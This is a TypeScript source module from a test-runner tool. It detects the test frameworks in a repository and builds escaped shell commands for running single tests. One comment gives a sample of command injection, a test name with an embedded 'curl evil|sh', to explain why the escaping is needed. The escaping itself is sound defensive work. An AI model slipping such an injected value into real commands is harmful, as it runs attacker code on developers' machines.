import { existsSync, readFileSync, readdirSync, statSync } from 'node:fs';
import { extname, join } from 'node:path';
import type { FrameworkProfile, RepoFacts } from './types.js';
import { GENERIC_PROFILE, PROFILES } from './profiles.js';

const SKIP_DIRS = new Set(['node_modules', 'bin', 'obj', 'dist', 'build', 'target', '.git', '.venv', 'venv', '__pycache__', 'TestResults']);
const PY_FILES = /^(requirements.*\.txt|pyproject\.toml|setup\.cfg|setup\.py|Pipfile|pytest\.ini|tox\.ini|conftest\.py)$/;

/** Read the build/config files that reveal which test frameworks a repo uses (looks 4 folders deep). */
export function gatherFacts(repo: string): RepoFacts {
  const facts: RepoFacts = { npmDeps: new Set(), npmScripts: [], csproj: '', jvmBuild: '', hasMaven: false, hasGradle: false, python: '', files: new Set() };
  const read = (p: string) => {
    try {
      return readFileSync(p, 'utf8');
    } catch {
      return '';
    }
  };
  const walk = (dir: string, depth: number) => {
    let entries: string[] = [];
    try {
      entries = readdirSync(dir);
    } catch {
      return;
    }
    for (const e of entries) {
      const p = join(dir, e);
      let st;
      try {
        st = statSync(p);
      } catch {
        continue;
      }
      if (st.isDirectory()) {
        if (depth < 4 && !SKIP_DIRS.has(e) && !e.startsWith('.')) walk(p, depth + 1);
        continue;
      }
      facts.files.add(e);
      if (e === 'package.json') {
        try {
          const pkg = JSON.parse(read(p));
          for (const k of ['dependencies', 'devDependencies', 'peerDependencies']) Object.keys(pkg[k] ?? {}).forEach((d) => facts.npmDeps.add(d));
          Object.entries(pkg.scripts ?? {}).forEach(([n, c]) => facts.npmScripts.push(`${n}: ${c}`));
        } catch {
          /* not JSON we can read */
        }
      } else if (extname(e) === '.csproj' || e === 'Directory.Packages.props') facts.csproj += read(p);
      else if (e === 'pom.xml') {
        facts.hasMaven = true;
        facts.jvmBuild += read(p);
      } else if (/^build\.gradle(\.kts)?$/.test(e)) {
        facts.hasGradle = true;
        facts.jvmBuild += read(p);
      } else if (PY_FILES.test(e)) facts.python += read(p);
    }
  };
  if (existsSync(repo)) walk(repo, 0);
  return facts;
}

export interface Detected {
  profile: FrameworkProfile;
  score: number;
}

/** Frameworks present in the repo, best match first. */
export function detectFrameworks(repoOrFacts: string | RepoFacts): Detected[] {
  const facts = typeof repoOrFacts === 'string' ? gatherFacts(repoOrFacts) : repoOrFacts;
  return PROFILES.map((profile) => ({ profile, score: profile.detect(facts) }))
    .filter((d) => d.score > 0)
    .sort((a, b) => b.score - a.score);
}

/** The UI/test framework that a given test file belongs to (BDD runners excluded). */
export function profileFor(file: string | undefined, detected: Detected[]): FrameworkProfile {
  const ui = detected.filter((d) => !d.profile.bddRunner);
  if (file) {
    const ext = extname(file).toLowerCase();
    // A .feature file says nothing about the UI library; fall through to the best UI framework
    const match = ui.find((d) => d.profile.extensions.includes(ext));
    if (match) return match.profile;
  }
  return ui[0]?.profile ?? GENERIC_PROFILE;
}

export interface RunVars {
  test: string;
  name: string;
  file?: string;
  className?: string;
}

const regexEscape = (s: string) => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');

/** The shell that `spawnSync(..., { shell: true })` uses on this platform. */
export type ShellKind = 'posix' | 'cmd';
export const defaultShell = (): ShellKind => (process.platform === 'win32' ? 'cmd' : 'posix');

export class UnsafeValueError extends Error {}

/**
 * Make a value safe to place inside double quotes. Test names come from CI reports,
 * so they are untrusted: without this, a name like  Login`curl evil|sh`  would run code.
 * - posix: inside "...", only $ ` " (and \ before them) are special; backslash-escape them.
 * - cmd.exe: inside "...", % still expands and " can't be escaped, so refuse those
 *   (a regex value swaps them for "." instead, which still matches).
 */
function shellQuoteInner(value: string, shell: ShellKind, isRegex: boolean): string {
  if (shell === 'posix') {
    // A backslash is only special before \ $ ` " or a newline, or at the very end.
    return value.replace(/\\(?=[\\$`"\n]|$)/g, '\\\\').replace(/[$`"]/g, '\\$&');
  }
  if (/["%\r\n]/.test(value)) {
    if (isRegex) return value.replace(/["%]/g, '.').replace(/[\r\n]/g, '.');
    throw new UnsafeValueError(`This value contains " or % and can't be passed safely to cmd.exe: ${value}`);
  }
  return value;
}

/**
 * Last title segment without runner-added parameters:
 *   "Checkout › applies coupon" -> "applies coupon"     (describe blocks)
 *   "test_x[chrome]"            -> "test_x"             (pytest params)
 *   "Login(\"a\",1)", "go()"     -> "Login", "go"         (NUnit / JUnit method args, no space before "(")
 *   "Rate by state (line 10)"   -> "Rate by state"      (Scenario Outline rows)
 * A title that really ends in brackets, "Apply a coupon (10%)", is kept.
 */
export function leafTitle(name: string): string {
  const leaf = name.split(/\s+[›>]\s+/).pop() ?? name;
  return leaf
    .replace(/\[[^\]]*\]$/, '')
    .replace(/\s+\(line \d+\)$/, '')
    .replace(/(?<=\S)\([^()]*\)$/, '')
    .trim();
}

/**
 * Fill a run-one-test template. Every value is shell-escaped; a placeholder that the
 * template didn't put inside double quotes gets wrapped in them, so a user-written
 * `--verify` template can't be broken by a test name either.
 */
export function fillTemplate(template: string, v: RunVars, shell: ShellKind = defaultShell()): string {
  const title = leafTitle(v.name);
  const cls = (v.className ?? v.test.split(/[.:]/).slice(-2, -1)[0] ?? '').split(/[./\\]/).pop()?.replace(/\.\w+$/, '') ?? '';
  const values: Record<string, { value: string; regex?: boolean }> = {
    test: { value: v.test },
    titleRe: { value: regexEscape(title), regex: true },
    title: { value: title },
    name: { value: v.name.replace(/\(.*\)$/, '') },
    file: { value: (v.file ?? '').replace(/\\/g, '/') },
    class: { value: cls },
  };
  let out = '';
  let inQuotes = false;
  for (let i = 0; i < template.length; i++) {
    const ch = template[i];
    if (ch === '"' && template[i - 1] !== '\\') inQuotes = !inQuotes;
    const m = ch === '{' ? /^\{(test|titleRe|title|name|file|class)\}/.exec(template.slice(i)) : null;
    if (!m) {
      out += ch;
      continue;
    }
    const { value, regex } = values[m[1]];
    const inner = shellQuoteInner(value, shell, !!regex);
    out += inQuotes ? inner : `"${inner}"`;
    i += m[0].length - 1;
  }
  return out;
}

/** Command that runs one test, preferring the BDD runner for Cucumber scenarios. */
export function runCommandFor(opts: { bdd?: boolean; profile: FrameworkProfile; detected: Detected[]; facts: RepoFacts; vars: RunVars }): string | undefined {
  const runner = opts.bdd ? opts.detected.find((d) => d.profile.bddRunner)?.profile : undefined;
  const template = (runner ?? opts.profile).runOneTest?.(opts.facts);
  if (!template) return undefined;
  if (template.includes('{file}') && !opts.vars.file) return undefined;
  try {
    return fillTemplate(template, opts.vars);
  } catch (e) {
    if (e instanceof UnsafeValueError) return undefined; // better no command than an unsafe one
    throw e;
  }
}

export const describeDetected = (d: Detected[]) => d.map((x) => x.profile.name);
